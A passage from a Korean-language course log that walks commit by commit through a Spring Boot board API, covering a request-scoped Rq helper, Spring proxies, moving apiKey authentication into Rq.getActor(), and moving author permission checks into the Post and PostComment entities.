98      ) {
99          String apiKey = authorization.replace("Bearer ", "");
100         Member actor = memberService.findByApiKey(apiKey).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
101 
102         Post post = postService.findById(postId).get();
103         PostComment postComment = post.findCommentById(id).get();
104 
105         if (!actor.equals(postComment.getAuthor()))
106             throw new ServiceException("403-1", "댓글 수정 권한이 없습니다.");
```

- **[63, 65~66]**, **[97, 99~100]** 인증: 두 메서드 모두 `Authorization` 헤더를 받아 요청한 회원을 찾습니다. 글 쪽과 같은 코드입니다.
- **[68~69]**, **[102~103]** 글을 찾고, 그 글의 댓글 중에서 `id`에 해당하는 댓글을 찾는 부분은 원래 있던 코드입니다.
- **[71~72]**, **[105~106]** 인가: 요청한 회원과 **댓글 작성자**(`postComment.getAuthor()`)를 `equals()`로 비교합니다(27강에서 본 `BaseEntity.equals()`, 타입과 `id`로 비교). 다르면 각각 `403-1 댓글 삭제 권한이 없습니다.`, `403-1 댓글 수정 권한이 없습니다.`를 던집니다. 글 작성자라도 남의 댓글은 고치거나 지울 수 없습니다.

**② `ApiV1PostCommentControllerTest.java`**

```java
100     @Test
101     @DisplayName("댓글 삭제")
102     void t3() throws Exception {
103         int postId = 1;
104         int id = 1;
105 
106         Post post = postService.findById(postId).get();
107         PostComment postComment = post.findCommentById(id).get();
108         Member actor = postComment.getAuthor();
109         String actorApiKey = actor.getApiKey();
110 
111         ResultActions resultActions = mvc
112                 .perform(
113                         delete("/api/v1/posts/%d/comments/%d".formatted(postId, id))
114                                 .header("Authorization", "Bearer " + actorApiKey)
```

- **[106~109]** 1번 글의 1번 댓글을 꺼내 **그 댓글의 작성자** `apiKey`를 준비합니다.
- **[114]** 그 `apiKey`를 헤더로 보냅니다. 댓글 수정 테스트 `t4`(132~140줄)도 같은 방식으로 바뀌었고, 두 테스트의 기대 결과(`200`, `200-1`)는 그대로입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 댓글 작성자가 삭제/수정 | `DELETE`/`PUT /api/v1/posts/1/comments/1` + 댓글 작성자의 apiKey | `200`, `200-1` |
| 다른 회원이 삭제 | 다른 회원의 apiKey | `403`, `403-1 댓글 삭제 권한이 없습니다.` |
| 다른 회원이 수정 | 다른 회원의 apiKey | `403`, `403-1 댓글 수정 권한이 없습니다.` |

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 31강: 컨트롤러 공통 기능을 모을 `Rq`를 `@RequestScope` 빈으로

30강까지 오면서 글/댓글 컨트롤러의 작성·수정·삭제 6개 메서드에 똑같은 코드가 반복됐습니다.

```java
@RequestHeader("Authorization") String authorization
...
String apiKey = authorization.replace("Bearer ", "");
Member actor = memberService.findByApiKey(apiKey).orElseThrow(...);
```

이런 "여러 컨트롤러가 공유하는 중복 기능"을 한곳에 모으려고 `Rq`(Request의 줄임) 클래스를 만듭니다. 31강에서는 틀만 만들고 실제 내용은 33강에서 채웁니다.

`Rq`가 다룰 것은 "지금 이 요청을 보낸 사람" 같은 **요청마다 다른 정보**입니다. 그래서 `Rq`에 `@RequestScope`를 붙입니다. 빈 **스코프**는 스프링이 그 빈 객체를 얼마나 오래, 몇 개 만들어 쓰는지를 정하는 것입니다.

| 스코프 | 인스턴스가 만들어지는 단위 |
|---|---|
| Singleton (기본값) | 애플리케이션 전체에 하나. 수명이 가장 깁니다. 지금까지 만든 컨트롤러·서비스가 모두 이것입니다 |
| Application | `ServletContext` 범위에 하나 |
| Session | HTTP 세션마다 하나 |
| **Request** | **HTTP 요청마다 하나**. 요청이 시작될 때 생기고 요청이 끝나면 사라집니다 |
| Prototype | 빈을 달라고 할 때마다 새로 하나. 수명이 가장 짧습니다 |

RequestScope 빈과 싱글톤 빈을 비교하면 다음과 같습니다.

| 구분 | RequestScope 빈 | Singleton 빈 |
|---|---|---|
| 생성 시점 | HTTP 요청마다 새로 생성 | 애플리케이션 시작 시 한 번 |
| 생명주기 | 요청 시작 → 생성, 요청 종료 → 소멸 | 앱 시작 → 생성, 앱 종료 → 소멸 |
| 상태 관리 | 요청별로 독립적인 상태 | 모든 요청이 공유하는 상태 |
| 사용 사례 | 사용자별 데이터, 요청별 컨텍스트 | 설정 정보, 공통 유틸리티 |
| 스레드 안전성 | 요청별로 따로라 안전 | 동시 접근 시 주의 필요 |
| 성능 | 요청마다 객체 생성 비용 | 생성 비용 없음 |

요청마다 따로 생기므로, 예를 들어 "현재 로그인한 회원" 같은 값을 필드에 담아도 다른 사람의 요청과 섞이지 않습니다. 커밋 하나(027)에서 `Rq`를 만들고, 컨트롤러에 주입해 싱글톤 빈과 무엇이 다른지 출력해 봅니다.

### 커밋 027: `@RequestScope` 빈 `Rq` 추가, 글 컨트롤러에 주입해 출력해 보기 (31강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | 새 파일. `@Component` + `@RequestScope` 빈, 아직 `null`만 돌려주는 `getActor()` |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `Rq`를 주입받고, 다건 조회 `getItems`에서 `memberService`와 `rq`를 콘솔에 출력 |

컨트롤러 공통 기능을 모을 `Rq`의 틀만 만들고, 싱글톤 빈(`MemberService`)과 요청 스코프 빈(`Rq`)이 어떻게 다른지 출력으로 확인하는 실험 코드를 넣습니다. 출력 코드는 다음 커밋(028)에서 지웁니다.

#### 코드 상세 설명

> 줄 번호는 027 커밋(원본 태그 031) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
1   package com.back.global.rq;
2   
3   import com.back.domain.member.member.entity.Member;
4   import org.springframework.stereotype.Component;
5   import org.springframework.web.context.annotation.RequestScope;
6   
7   @Component
8   @RequestScope
9   public class Rq {
10      public Member getActor() {
11          return null;
12      }
13  }
```

- **[1]** 특정 도메인(글, 회원)에 속하지 않고 여러 컨트롤러가 함께 쓸 것이라 `global` 아래 `rq` 패키지에 둡니다.
- **[7]** `@Component`: 스프링이 이 클래스를 빈으로 등록합니다. 그래서 컨트롤러가 생성자로 주입받을 수 있습니다.
- **[8]** `@RequestScope`: 이 빈의 스코프를 **요청(request)** 으로 정합니다. 기본값인 싱글톤과 달리, HTTP 요청이 들어올 때마다 새 `Rq` 객체가 만들어지고 요청이 끝나면 버려집니다.
- **[10~12]** 앞으로 "현재 요청을 보낸 회원"을 돌려줄 `getActor()`입니다. 지금은 틀만 있어서 `null`을 돌려주며, 아직 아무 곳에서도 호출하지 않습니다. 33강에서 내용을 채웁니다.

**② `ApiV1PostController.java`**

```java
28  public class ApiV1PostController {
29      private final PostService postService;
30      private final MemberService memberService;
31      private final Rq rq;
32  
33      @GetMapping
34      @Transactional(readOnly = true)
35      @Operation(summary = "다건 조회")
36      public List<PostDto> getItems() {
37          List<Post> items = postService.findAll();
38  
39          System.out.println("memberService : " + memberService);
40          System.out.println("rq1 : " + rq);
```

- **[31]** 다른 의존성처럼 `final` 필드로 선언해 `@RequiredArgsConstructor`가 만든 생성자로 주입받습니다. 컨트롤러는 싱글톤이라 앱 시작 시 한 번 만들어지는데, 그때는 요청이 없으므로 진짜 `Rq`가 아직 없습니다. 그런데도 주입이 되는 이유(프록시)는 32강에서 설명합니다.
- **[39~40]** 실험용 출력입니다. 문자열에 객체를 이어 붙이면 그 객체의 `toString()` 결과(기본은 `클래스이름@해시값`)가 찍힙니다. `GET /api/v1/posts`를 여러 번 보내 보면 싱글톤인 `memberService`는 매번 같은 값이 찍히지만, `rq`는 요청마다 다른 `Rq` 객체를 가리키므로 해시값이 바뀝니다.

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 32강: `rq`에 접근할 때마다 새 객체가 생기지는 않는다

31강에서 이상한 점이 하나 있습니다. 컨트롤러는 **싱글톤**이라 애플리케이션이 시작될 때 딱 한 번 만들어지고, 그때 생성자로 `Rq`를 받아 `private final Rq rq` 필드에 넣습니다. 그런데 `Rq`는 **요청마다** 생기는 빈이고, 앱이 시작되는 순간에는 요청이 하나도 없습니다. 그럼 컨트롤러의 `rq` 필드에는 무엇이 들어 있을까요?

답은 **프록시(대리) 객체**입니다. `@RequestScope`가 붙은 빈을 주입하면 스프링은 진짜 `Rq` 대신 `Rq`처럼 생긴 프록시를 하나 넣어 둡니다(`@RequestScope`는 기본으로 이런 클래스 기반 프록시를 쓰도록 되어 있습니다). 컨트롤러가 `rq.getActor()`처럼 `rq`를 쓸 때마다, 프록시가 "지금 처리 중인 요청에 해당하는 진짜 `Rq`"를 찾아 그 객체에게 호출을 넘겨(토스) 줍니다.

```text
요청 1: controller → rq(프록시) → 요청 1의 Rq   (처음 접근: 객체 생성 후 메서드 호출)
        controller → rq(프록시) → 요청 1의 Rq   (두 번째 접근: 이미 있으니 메서드 호출만)
        요청 1 끝 → 요청 1의 Rq 소멸
요청 2: controller → rq(프록시) → 요청 2의 Rq   (새 요청이니 새 객체 생성)
        요청 2 끝 → 요청 2의 Rq 소멸
```

그래서 이름이 RequestScope라도 **접근할 때마다** 새 객체가 생기는 것은 아닙니다. **하나의 요청/응답 주기 안에서는** `rq`를 몇 번 쓰든 같은 `Rq` 객체가 쓰이고, 요청이 바뀌어야 새 객체가 생깁니다. 참고로 브라우저에서 새로고침(F5, Cmd+R)을 두 번 누르는 것은 서로 다른 요청 2개를 보낸 것입니다.

이 강의 커밋(028)은 31강에서 넣었던 확인용 출력 코드를 걷어 내는 정리 작업입니다.

### 커밋 028: 글 컨트롤러에서 `Rq` 확인용 코드 제거 (32강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | 027에서 넣은 `Rq` import, `rq` 필드, `getItems`의 출력 2줄 삭제 |

31·32강의 실험이 끝났으니 출력 코드를 걷어 냅니다. 이 파일은 024 커밋(28강) 시점과 똑같은 내용으로 돌아갑니다. `Rq.java`는 그대로 남아 있으며 33강에서 사용합니다.

#### 코드 상세 설명

> 줄 번호는 028 커밋(원본 태그 032) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostController.java`**

```java
27  public class ApiV1PostController {
28      private final PostService postService;
29      private final MemberService memberService;
30  
31      @GetMapping
32      @Transactional(readOnly = true)
33      @Operation(summary = "다건 조회")
34      public List<PostDto> getItems() {
35          List<Post> items = postService.findAll();
36  
37          return items
```

- **[28~29]** `private final Rq rq;`가 빠졌습니다. 아직 `Rq`를 실제로 쓰는 곳이 없으므로 주입도 받지 않습니다.
- **[35~37]** `memberService`와 `rq`를 출력하던 두 줄이 빠지고, 다건 조회는 원래대로 글 목록만 돌려줍니다.

32강에서 정리한 핵심은 코드가 아니라 동작 방식입니다. 컨트롤러의 `rq` 필드에는 진짜 `Rq`가 아니라 **프록시**가 들어 있고, `rq`를 쓸 때마다 프록시가 현재 요청의 진짜 `Rq`로 호출을 넘겨 줍니다. 같은 요청 안에서 여러 번 써도 `Rq` 객체는 하나이고, 새 요청이 와야 새 객체가 생깁니다(32강 설명 참고).

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 33강: 컨트롤러의 인증 코드를 `Rq.getActor()`로 옮기기

31·32강에서 `Rq`를 요청마다 따로 쓰이는 빈으로 준비했으니, 이제 실제로 중복 코드를 옮깁니다. 글/댓글 컨트롤러의 작성·수정·삭제 6개 메서드가 각자 하던 "`Authorization` 헤더 받기 → `Bearer ` 떼기 → `apiKey`로 회원 찾기"를 `Rq.getActor()` 한 메서드에 모으고, 컨트롤러는 `Member actor = rq.getActor();` 한 줄만 남깁니다.

`Rq`는 헤더를 매개변수로 받는 대신 `HttpServletRequest`(현재 HTTP 요청 전체를 나타내는 서블릿 객체)를 주입받아 직접 꺼내 읽습니다. 커밋 하나(029)입니다.

### 커밋 029: 컨트롤러의 인증 코드를 `Rq.getActor()`로 옮김 (33강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `MemberService`, `HttpServletRequest`를 주입받고, `getActor()`가 `Authorization` 헤더를 읽어 회원을 찾아 돌려주도록 구현 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `MemberService` 대신 `Rq` 주입. `delete`·`write`·`modify`에서 헤더 매개변수와 인증 코드를 지우고 `rq.getActor()` 호출 |
| `src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java` | 위와 같음(댓글의 `delete`·`modify`·`write`) |

6개 메서드에 흩어져 있던 인증 코드를 `Rq` 한곳으로 모으는 리팩토링입니다. 정상 요청의 결과는 그대로이고, 테스트 코드는 바뀌지 않았습니다. 다만 인증 실패 응답이 바뀝니다. 헤더 누락이 25강의 `400-1` 대신 `401-1`이 되고, `Bearer` 형식이 아니면 `401-2`, 없는 `apiKey`면 `401-3`으로 나뉩니다.

#### 코드 상세 설명

> 줄 번호는 029 커밋(원본 태그 033) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
11  @Component
12  @RequestScope
13  @RequiredArgsConstructor
14  public class Rq {
15      private final MemberService memberService;
16      private final HttpServletRequest req;
17  
18      public Member getActor() {
19          String headerAuthorization = req.getHeader("Authorization");
20  
21          if (headerAuthorization == null || headerAuthorization.isBlank())
22              throw new ServiceException("401-1", "Authorization 헤더가 존재하지 않습니다.");
23  
24          if (!headerAuthorization.startsWith("Bearer "))
25              throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
26  
27          String apiKey = headerAuthorization.substring("Bearer ".length()).trim();
28  
29          Member member = memberService
30                  .findByApiKey(apiKey)
31                  .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
32  
33          return member;
34      }
35  }
```

- **[13, 15~16]** `@RequiredArgsConstructor`로 생성자 주입을 받습니다. `Rq`도 스프링 빈이라 다른 빈을 주입받을 수 있습니다.
  - `MemberService`: `apiKey`로 회원을 찾는 데 씁니다. 컨트롤러가 하던 일을 넘겨받았습니다.
  - `HttpServletRequest`: 서블릿이 HTTP 요청 하나를 표현하는 객체입니다. 헤더, 파라미터, 주소 등 요청의 모든 정보를 꺼낼 수 있습니다. 컨트롤러처럼 `@RequestHeader`를 매개변수로 받을 수 없으니, 요청 객체를 직접 받아 필요한 헤더를 꺼냅니다.
- **[19]** `req.getHeader("Authorization")`: `Authorization` 헤더 값을 읽습니다. 헤더가 없으면 `null`이 돌아옵니다(예외가 아님).
- **[21~22]** 헤더가 없거나 공백뿐이면 `401-1`. `@RequestHeader`를 쓰던 때는 스프링이 `MissingRequestHeaderException`(25강, `400-1`)을 던졌지만, 이제 직접 검사하므로 인증 실패를 뜻하는 `401`로 응답합니다.
- **[24~25]** 값이 `Bearer `로 시작하지 않으면 `401-2`. 이전의 `replace("Bearer ", "")`는 접두어가 없어도 그냥 넘어갔지만, 이제는 형식을 확인합니다.
- **[27]** `substring("Bearer ".length())`로 앞의 7글자를 잘라 내고 `trim()`으로 앞뒤 공백을 없앱니다. `replace`와 달리 **맨 앞의** `Bearer `만 정확히 떼어 냅니다.
- **[29~31]** `apiKey`로 회원을 찾고, 없으면 `401-3`.
- **[11~12]** 아직 31강에서 붙인 `@RequestScope`가 그대로입니다(35강에서 뺍니다).

**② `ApiV1PostController.java`**

```java
8   import com.back.global.rq.Rq;
...
28      private final PostService postService;
29      private final Rq rq;
...
57      public RsData<Void> delete(@PathVariable int id) {
58          Member actor = rq.getActor();
...
87      public RsData<PostDto> write(
88              @RequestBody @Valid PostWriteReqBody reqBody
89      ) {
90          Member actor = rq.getActor();
...
115     public RsData<Void> modify(
116             @PathVariable int id,
117             @RequestBody @Valid PostModifyReqBody reqBody
118     ) {
119         Member actor = rq.getActor();
...
123         if (!actor.equals(post.getAuthor()))
124             throw new ServiceException("403-1", "글 수정 권한이 없습니다.");
```

- **[29]** 컨트롤러가 더 이상 `MemberService`를 직접 쓰지 않으므로 그 필드와 import를 지우고 `Rq`를 주입받습니다. 32강에서 본 것처럼 이 `rq`는 프록시이고, 호출할 때마다 현재 요청의 `Rq`로 연결됩니다.
- **[57~58], [87~90], [115~119]** 세 메서드 모두 `@RequestHeader("Authorization") String authorization` 매개변수와 `apiKey` 추출·회원 조회 두 줄이 사라지고 `Member actor = rq.getActor();` 한 줄로 바뀌었습니다. 컨트롤러는 "현재 회원을 달라"고만 하고, 어디서 어떻게 알아내는지는 `Rq`가 책임집니다.
- **[123~124]** 권한 체크(인가)는 그대로 컨트롤러에 남습니다. `Rq`가 맡는 것은 인증(누구인가)까지입니다.

**③ `ApiV1PostCommentController.java`**

```java
28      private final Rq rq;
...
60      public RsData<Void> delete(
61              @PathVariable int postId,
62              @PathVariable int id
63      ) {
64          Member actor = rq.getActor();
...
91      public RsData<Void> modify(
...
96          Member actor = rq.getActor();
...
123     public RsData<PostCommentDto> write(
124             @PathVariable int postId,
125             @Valid @RequestBody PostCommentWriteReqBody reqBody
126     ) {
127         Member actor = rq.getActor();
```

- **[28, 64, 96, 127]** 글 컨트롤러와 같은 방식입니다. `MemberService` 대신 `Rq`를 주입받고, 세 메서드가 `rq.getActor()`로 회원을 얻습니다. 댓글 수정·삭제의 작성자 비교는 그대로 남아 있습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 정상 | `Authorization: Bearer {apiKey}` | 이전과 같음 |
| 헤더 없음 | `Authorization` 헤더 없이 요청 | `401`, `401-1 Authorization 헤더가 존재하지 않습니다.` |
| `Bearer` 형식 아님 | `Authorization: {apiKey}` | `401`, `401-2 Authorization 헤더가 Bearer 형식이 아닙니다.` |
| 없는 apiKey | `Authorization: Bearer wrong` | `401`, `401-3 API 키가 유효하지 않습니다.` |

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 34강: `Rq`는 컨트롤러 중복 코드를 모아 두는 곳 (커밋 없음)

33강에서 컨트롤러마다 반복되던 "헤더에서 `apiKey`를 꺼내 회원을 찾는" 코드를 `Rq.getActor()` 하나로 모았습니다. 34강은 `Rq`가 무엇인지 정리합니다.

- `Rq`는 거창한 새 계층이 아니라, 단순히 **컨트롤러 수준에서 반복되는 코드를 모아 두는 클래스**입니다.
- 지금 들어 있는 것은 "요청 헤더를 읽어 현재 요청한 회원을 찾는" `getActor()` 하나지만, 앞으로도 여러 컨트롤러가 똑같이 반복하는 요청 관련 코드가 생기면 이곳으로 옮깁니다.

## 35강: 사실 `Rq`에 `@RequestScope`를 빼도 된다

31강에서 `Rq`에 `@RequestScope`를 붙인 이유는 이랬습니다. `Rq`는 `HttpServletRequest`를 다뤄야 하고, `HttpServletRequest`는 **요청당 1개**만 존재하는 객체입니다. 그러니 `Rq`도 요청당 1개씩 만들면 각 `Rq`가 자기 요청의 `HttpServletRequest`를 들고 있어서 서로 섞이지 않습니다.

그런데 `@RequestScope`를 빼서 `Rq`를 싱글톤(애플리케이션 전체에 1개)으로 만들어도 문제가 없습니다. 싱글톤 `Rq`의 필드 `private final HttpServletRequest req`에 들어오는 것이 특정 요청의 진짜 `HttpServletRequest`가 아니라 **프록시**이기 때문입니다. 32강에서 컨트롤러의 `rq` 필드가 프록시였던 것과 같은 원리입니다. `req.getHeader(...)`를 부를 때마다 프록시가 **지금 처리 중인 요청의 실제 `HttpServletRequest`** 에게 호출을 넘겨 줍니다.

```text
요청 1 처리 중: Rq → req(프록시) → 요청 1의 HttpServletRequest
요청 2 처리 중: Rq → req(프록시) → 요청 2의 HttpServletRequest
```

강의에서는 이를 호텔에 비유합니다.

- `HttpServletRequest`는 **손님의 카드키**입니다. 요청(손님) 하나가 들어올 때마다 카드키가 1장 발급됩니다.
- `Rq`는 **호텔 직원**이고, 직원은 카드키를 딱 1장만 들 수 있습니다. 직원이 특정 손님의 **실물 카드키**를 들고 있는 구조라면 손님마다 전담 직원이 따로 있어야 합니다. 이것이 `@RequestScope`를 붙였던 처음 생각입니다.
- 하지만 스프링이 싱글톤 `Rq` 직원에게 쥐여 주는 것은 실물 카드키가 아니라 **마법의 카드키**입니다. A 손님을 응대 중이면 A의 카드키처럼, B 손님을 응대 중이면 B의 카드키처럼 동작합니다. 그래서 직원이 1명이어도 카드키가 섞이지 않습니다.

오히려 `@RequestScope`를 빼면 요청마다 `Rq` 객체를 만들지 않아도 되므로 더 좋습니다.

단, 조건이 있습니다. 이것은 `Rq`가 `HttpServletRequest`를 **읽기만 하는 도우미**일 때의 이야기입니다. 만약 `Rq` 안에 `private Member loginMember;`처럼 **요청별 값을 필드에 직접 저장**한다면, 직원이 손님의 카드키나 개인정보를 자기 주머니에 넣어 두는 것과 같아서 다른 요청과 값이 섞일 수 있습니다. 그때는 `@RequestScope`가 맞습니다.

| `Rq`가 하는 일 | 스코프 |
|---|---|
| `request`를 읽기만 함 | 싱글톤 가능 |
| 요청별 값을 필드에 저장함 | `@RequestScope` 권장 |

지금 `Rq`의 필드는 싱글톤 `MemberService`와 프록시 `HttpServletRequest` 둘뿐이고 요청별 값을 저장하지 않으므로 첫 번째 경우입니다. 커밋 하나(030)입니다.

### 커밋 030: `Rq`에서 `@RequestScope` 제거 (35강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `@RequestScope` 어노테이션과 import 삭제 |

`Rq`를 요청마다 만드는 빈에서 **싱글톤** 빈으로 바꿉니다. 어노테이션 한 줄만 빠지고 동작은 그대로입니다.

#### 코드 상세 설명

> 줄 번호는 030 커밋(원본 태그 035) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
8   import org.springframework.stereotype.Component;
9   
10  @Component
11  @RequiredArgsConstructor
12  public class Rq {
13      private final MemberService memberService;
14      private final HttpServletRequest req;
15  
16      public Member getActor() {
17          String headerAuthorization = req.getHeader("Authorization");
```

- **[10~11]** `@RequestScope`가 빠져 `@Component`만 남았습니다. 스코프를 따로 정하지 않으면 기본값인 싱글톤이므로, 이제 `Rq` 객체는 애플리케이션 전체에 하나만 만들어지고 모든 요청이 그 하나를 함께 씁니다. 컨트롤러에 들어가는 `rq`도 이제 프록시가 아니라 이 `Rq` 객체 자체입니다.
- **[14]** 그래도 요청이 섞이지 않는 이유가 이 줄입니다. 싱글톤 `Rq`에 주입된 `req`는 특정 요청의 진짜 `HttpServletRequest`가 아니라 **프록시**이고, `req.getHeader(...)`를 부를 때마다 **지금 처리 중인 요청**의 실제 `HttpServletRequest`로 호출을 넘겨 줍니다. A 요청을 처리하는 중이면 A의 헤더를, B 요청 중이면 B의 헤더를 읽습니다(35강의 "마법의 카드키").
- **[13~14]** `Rq`의 필드는 싱글톤 `MemberService`와 프록시 `req` 둘뿐이고, `getActor()`는 요청에서 값을 **읽기만** 할 뿐 결과를 필드에 저장하지 않습니다. 그래서 모든 요청이 `Rq` 하나를 공유해도 안전합니다. 만약 `private Member loginMember;`처럼 요청별 값을 필드에 담는다면 다시 `@RequestScope`가 필요합니다.
- 요청마다 `Rq` 객체를 새로 만들지 않아도 되므로 오히려 더 좋습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 36강: 권한 체크 로직을 엔티티로 옮기기

35강까지 글·댓글의 수정/삭제 API는 컨트롤러 안에서 `if (!actor.equals(post.getAuthor())) throw ...`로 직접 권한을 확인했습니다. 이번 강에서는 이 확인을 `Post`, `PostComment` 엔티티의 메서드(`checkActorCanModify`, `checkActorCanDelete`)로 옮깁니다.

강의에서는 먼저 두 용어를 정리합니다.

- **인증(Authentication)**: "너 누구야?" 요청한 사용자가 누구인지 확인하는 것입니다. 신분증(여기서는 `apiKey`)이 위조되지 않았는지 확인하는 것도 포함됩니다. 지금 코드에서는 `Rq.getActor()`가 이 일을 합니다.
- **인가(Authorization)**: "너 이거 할 수 있어?" 확인된 사용자가 특정 작업을 할 권한이 있는지 확인하는 것입니다. "이 글의 작성자인가?"가 바로 인가입니다.

비즈니스 로직을 담을 수 있는 곳은 서비스와 엔티티입니다. "작성자만 수정·삭제할 수 있다"는 글 자체의 규칙이므로 엔티티에 두면, 컨트롤러는 `post.checkActorCanModify(actor)` 한 줄만 부르면 됩니다. 커밋은 031 하나입니다.

### 커밋 031: 글/댓글 권한 체크를 엔티티의 `checkActorCanModify`·`checkActorCanDelete`로 옮김 (36강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/entity/Post.java` | `checkActorCanModify`, `checkActorCanDelete` 추가, `ServiceException` import 추가 |
| `src/main/java/com/back/domain/post/postComment/entity/PostComment.java` | 같은 이름의 두 메서드 추가, `ServiceException` import 추가 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `delete`, `modify`의 `if` 권한 체크를 엔티티 메서드 호출로 교체, 쓰지 않게 된 `ServiceException` import 삭제 |
| `src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java` | 위와 같음(댓글) |

권한 체크 코드의 위치를 옮기는 리팩토링입니다. 다만 결과 코드가 하나 정리됩니다. 35강까지는 글 삭제 권한이 없을 때도 `403-1 글 수정 권한이 없습니다.`가 나갔고(수정 쪽 코드를 그대로 복사한 흔적), 댓글 삭제도 `403-1`이었습니다. 이제 **수정은 `403-1`, 삭제는 `403-2`** 로 나뉘고 메시지도 각각 맞게 바뀝니다.

#### 코드 상세 설명

> 줄 번호는 031 커밋(원본 태그 036) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Post.java`**

```java
5   import com.back.global.exception.ServiceException;
...
24      @ManyToOne
25      private Member author;
...
63      public void checkActorCanModify(Member actor) {
64          if (!author.equals(actor))
65              throw new ServiceException("403-1", "글 수정 권한이 없습니다.");
66      }
67
68      public void checkActorCanDelete(Member actor) {
69          if (!author.equals(actor))
70              throw new ServiceException("403-2", "글 삭제 권한이 없습니다.");
71      }
```

- **[63~66]** "이 `actor`가 이 글을 수정할 수 있는가"를 글 스스로 판단합니다. 엔티티는 자기 필드 `author`를 바로 볼 수 있으므로 `post.getAuthor()`를 꺼낼 필요가 없습니다.
- **[64]** `author.equals(actor)`는 `BaseEntity`에서 재정의한 `equals`를 씁니다. 같은 클래스이고 `id`가 같으면 같은 회원으로 봅니다. 그래서 DB에서 따로 조회해 온 `Member` 객체끼리도 비교가 됩니다.
- **[65], [70]** 권한이 없으면 예외를 던지고 끝냅니다. 반환값 없이(`void`) 예외로 실패를 알리므로, 호출하는 쪽은 "통과하면 다음 줄로 간다"고만 생각하면 됩니다. 던진 `ServiceException`은 지금까지처럼 `GlobalExceptionHandler`가 받아 결과 코드 앞 세 자리(403)를 HTTP 상태로 내려 줍니다.
- 수정은 `403-1`, 삭제는 `403-2`로 결과 코드를 구분했습니다.

**② `PostComment.java`**

```java
34      public void checkActorCanModify(Member actor) {
35          if (!author.equals(actor))
36              throw new ServiceException("403-1", "댓글 수정 권한이 없습니다.");
37      }
38
39      public void checkActorCanDelete(Member actor) {
40          if (!author.equals(actor))
41              throw new ServiceException("403-2", "댓글 삭제 권한이 없습니다.");
42      }
```

- **[34~42]** 글과 같은 모양입니다. 메서드 이름을 똑같이 맞춰 두어 글이든 댓글이든 같은 방식으로 권한을 확인합니다.

**③ `ApiV1PostController.java`**

```java
56      public RsData<Void> delete(@PathVariable int id) {
57          Member actor = rq.getActor();
58
59          Post post = postService.findById(id).get();
60
61          post.checkActorCanDelete(actor);
62
63          postService.delete(post);
...
117         Member actor = rq.getActor();
118
119         Post post = postService.findById(id).get();
120
121         post.checkActorCanModify(actor);
122
123         postService.modify(post, reqBody.title, reqBody.content);
```

- **[57]** 인증: 요청한 사람이 누구인지 `Rq`로 알아냅니다.
- **[61], [121]** 인가: 두 줄짜리 `if`가 엔티티 메서드 호출 한 줄로 바뀌었습니다. 이전에는 삭제(`delete`)에서도 `403-1 글 수정 권한이 없습니다.`를 던지고 있었는데, 이제 `checkActorCanDelete`가 `403-2 글 삭제 권한이 없습니다.`를 던집니다.
- 컨트롤러가 더 이상 `ServiceException`을 직접 쓰지 않으므로 import를 지웠습니다.

**④ `ApiV1PostCommentController.java`**

```java
63          Member actor = rq.getActor();
64
65          Post post = postService.findById(postId).get();
66          PostComment postComment = post.findCommentById(id).get();
67
68          postComment.checkActorCanDelete(actor);
...
94          Member actor = rq.getActor();
95
96          Post post = postService.findById(postId).get();
97          PostComment postComment = post.findCommentById(id).get();
98
99          postComment.checkActorCanModify(actor);
```

- **[68]** 댓글 삭제(`delete`). 이전에는 `403-1`이었는데 이제 `403-2 댓글 삭제 권한이 없습니다.`입니다.
- **[99]** 댓글 수정(`modify`). `403-1 댓글 수정 권한이 없습니다.`로 이전과 같습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 37강: 인증 정보 없이 글 쓰기 테스트

36강에서 인증과 인가를 구분했으니, 37~39강에서는 **인증·인가가 실패하는 경우**를 테스트케이스로 하나씩 채웁니다. 지금까지의 테스트는 대부분 "정상 요청이 성공하는가"와 "입력값이 잘못되면 400이 나오는가"였습니다.

강의에서는 권한 체크 테스트를 왜 꼼꼼히 만들어야 하는지 설명합니다. 유효성 체크는 `@Valid`, `@NotBlank` 같은 어노테이션이 해 주고, 이 어노테이션 자체에 버그가 있을 확률은 낮습니다. 반면 권한 체크는 개발자가 직접 코드로 쓰기 때문에 실수할 확률이 큽니다(실제로 36강 전까지 글 삭제가 `글 수정 권한이 없습니다.`를 내보내고 있었습니다). 그래서 권한 체크는 테스트로 촘촘히 막아 두는 것이 좋습니다.

